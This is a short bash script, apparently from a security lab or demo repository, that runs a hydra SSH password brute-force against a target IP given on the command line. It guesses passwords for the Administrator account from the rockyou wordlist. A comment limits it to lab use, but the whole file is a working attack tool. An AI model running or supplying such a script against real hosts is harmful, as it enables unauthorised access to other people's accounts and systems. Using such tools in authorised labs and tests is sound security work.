#!/bin/bash
# attacks/bruteforce.sh
# Simple hydra brute-force example for demo (use responsibly, only in lab)
if [ -z "$1" ]; then
  echo "Usage: ./bruteforce.sh <target-ip>"
  exit 1
fi
TARGET=$1
USER=Administrator
WORDLIST=/usr/share/wordlists/rockyou.txt
echo "[*] Running SSH brute-force demo against $TARGET (user $USER)"
hydra -l $USER -P $WORDLIST -t 4 ssh://$TARGET
